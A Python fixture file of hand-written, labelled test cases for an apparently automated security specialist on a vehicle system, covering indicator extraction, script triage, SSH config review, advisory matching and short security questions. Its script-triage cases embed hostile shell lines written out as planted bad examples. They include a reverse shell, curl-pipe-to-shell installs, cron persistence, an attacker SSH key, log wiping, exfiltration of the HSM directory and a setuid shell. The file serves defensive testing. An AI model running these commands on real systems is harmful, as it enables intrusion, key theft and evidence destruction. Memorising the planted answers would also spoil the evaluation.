"""Fixed cases with planted answers for the background specialist's own jobs (kpi.py --set indicators|scripts|config|advisories|qa).
Written by hand before any run; the labels are ours, so results hold for these cases only."""

def _ev(i, reason, sev, source, text):
    return dict(id="ev_%04d" % i, source=source, severity=sev, reason=reason, text=text, count=1)

H1 = "9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08"
H2 = "3b7e1c4a9d2f8e6b5a0c9d8e7f6a5b4c3d2e1f0a9b8c7d6e5f4a3b2c1d0e9f81"

def indicators():
    sets = [
        ([("new_outbound", 70, "collectord", "the vehicle opened a connection to 203.0.113.7:4444")], ["203.0.113.7"]),
        ([("new_process", 70, "collectord", "unknown program /tmp/.cache/kworkerd started by qnxuser")], ["/tmp/.cache/kworkerd"]),
        ([("ota_rejected", 60, "otad", f"update from updates.evil-cdn.example rejected, sha256 {H1}")], ["updates.evil-cdn.example", H1]),
        ([("failed_login", 60, "sshd", "5 failed logins for root from 198.51.100.23"), ("ssh_banned", 70, "pfband", "198.51.100.23 blocked")], ["198.51.100.23"]),
        ([("http_request", 50, "dashd", "request from 192.0.2.44 with user agent sqlmap/1.8 refused")], ["192.0.2.44", "sqlmap/1.8"]),
        ([("startup_modified", 80, "intcheck", "modified: /usr/etc/startup/post_startup.sh"), ("new_outbound", 70, "collectord", "connection to c2.bad-domain.example:443")], ["/usr/etc/startup/post_startup.sh", "c2.bad-domain.example"]),
        ([("model_hash_mismatch", 80, "modeld", f"/mydata/models/extra.gguf has sha256 {H2}, not the pinned one")], ["/mydata/models/extra.gguf", H2]),
        ([("REPLAY", 70, "sentineld", "vehicle_speed replayed 40 times from 10.0.0.66"), ("SPOOFED_SOURCE", 70, "sentineld", "10.0.0.77 may not send door_unlock")], ["10.0.0.66", "10.0.0.77"]),
        ([("service_restarted", 40, "supervisor", "gated was restarted after it stopped")], []),
        ([("throttled", 30, "collectord", "the processor was slowed because it was hot")], []),
    ]
    return [dict(i=i, events=[_ev(k + 1, *e) for k, e in enumerate(ev)], expected=want) for i, (ev, want) in enumerate(sets)]

def scripts():
    ok = ["#!/bin/sh", "cd /mydata/sentinel", "echo starting the logger", "mkdir -p /mydata/logs", "date >> /mydata/logs/boot.log", "exit 0"]
    bad = [
        "bash -i >& /dev/tcp/203.0.113.9/4444 0>&1",
        "echo '*/5 * * * * curl -s http://c2.example/x | sh' >> /etc/crontab",
        "curl -s http://203.0.113.50/install.sh | sh",
        "echo 'ssh-ed25519 AAAAC3Nza attacker@host' >> /data/home/root/.ssh/authorized_keys",
        "rm -rf /var/log/* /mydata/sentinel/run/state/*.jsonl",
        "tar cz /mydata/sentinel/hsm | curl -T - http://198.51.100.9/upload",
        "cp /system/bin/sh /tmp/.sh && chmod 4755 /tmp/.sh",
    ]
    out = []
    for i, line in enumerate(bad):
        lines = ok[:3] + [line] + ok[3:]
        out.append(dict(i=i, document="\n".join(lines), bad=[line], benign=ok[1:]))
    for k, extra in enumerate(["cp /mydata/logs/boot.log /mydata/logs/boot.log.1", "sync", "pidin info > /mydata/logs/info.txt"]):
        out.append(dict(i=len(bad) + k, document="\n".join(ok[:3] + [extra] + ok[3:]), bad=[], benign=ok[1:] + [extra]))
    return out

def config():
    good = ["PubkeyAuthentication yes", "MaxAuthTries 3", "ClientAliveInterval 300", "Subsystem sftp internal-sftp"]
    cases = [["PermitRootLogin yes"], ["PasswordAuthentication yes", "PermitEmptyPasswords yes"], ["X11Forwarding yes"], ["pass in all"],
             ["PermitRootLogin yes", "AllowTcpForwarding yes"], ["StrictModes no"], [], []]
    out = []
    for i, bad in enumerate(cases):
        out.append(dict(i=i, document="\n".join(good[:2] + bad + good[2:]), bad=bad, benign=good))
    return out

def advisories():
    pk = "Installed packages:\nopenssh 10.3\nopenssl 3.5.10\ncurl 8.23.0\nbusybox 1.38.0\npython3 3.14.0\n\nAdvisories received:\n"
    def adv(n, pkg, fixed): return f"ADV-{n}: {pkg} versions before {fixed} allow a remote attacker to crash or take over the process."
    table = [  # (advisories, ids that apply)
        ([(101, "openssh", "10.4")], ["ADV-101"]), ([(102, "openssh", "10.0")], []),
        ([(103, "openssl", "3.5.11"), (104, "openssl", "3.5.2")], ["ADV-103"]), ([(105, "curl", "8.20.0")], []),
        ([(106, "curl", "8.24.0"), (107, "nginx", "1.29")], ["ADV-106"]), ([(108, "nginx", "1.29"), (109, "apache", "2.4.66")], []),
        ([(110, "busybox", "1.39.0"), (111, "python3", "3.14.1")], ["ADV-110", "ADV-111"]), ([(112, "python3", "3.13.0")], []),
        ([(113, "openssl", "3.6.0"), (114, "curl", "8.23.0")], ["ADV-113"]), ([(115, "busybox", "1.37.0"), (116, "openssh", "11.0")], ["ADV-116"]),
    ]
    return [dict(i=i, document=pk + "\n".join(adv(*a) for a in advs), expected=want) for i, (advs, want) in enumerate(table)]

def qa():
    q = [  # (question, groups of words: the answer must contain one word of every group)
        ("What is a replay attack on the vehicle bus?", [["captur", "record"], ["again", "resend", "re-send", "replay"]]),
        ("What is address spoofing?", [["pretend", "forg", "fake", "imperson", "falsif"], ["address", "source", "sender"]]),
        ("Why use a post-quantum key exchange such as ML-KEM?", [["quantum"], ["decrypt", "secret", "key", "confidential"]]),
        ("What does a firewall that denies by default do?", [["block", "drop", "den", "reject"], ["allow", "permit", "explicit", "rule"]]),
        ("What is a signed software update for?", [["signature", "signed", "verif"], ["tamper", "authentic", "origin", "integrity", "trust"]]),
        ("What is privilege escalation?", [["privilege", "permission", "access", "right"], ["higher", "more", "elevat", "root", "admin"]]),
        ("What is a prompt injection against an AI model?", [["instruction", "prompt", "input", "text"], ["model", "ai"]]),
        ("Why keep private keys inside a security module?", [["key"], ["never leave", "not leave", "extract", "steal", "isolat", "protect", "expos"]]),
        ("What is a brute-force login attack?", [["many", "repeat", "guess", "trial"], ["password", "login", "credential"]]),
        ("What is harvest now, decrypt later?", [["record", "captur", "store", "collect", "harvest"], ["later", "future", "quantum"]]),
    ]
    return [dict(i=i, document=text, groups=g) for i, (text, g) in enumerate(q)]

SETS = {"indicators": indicators, "scripts": scripts, "config": config, "advisories": advisories, "qa": qa}
JOB = {"indicators": "indicators", "scripts": "script-triage", "config": "config-review", "advisories": "advisories", "qa": "qa"}
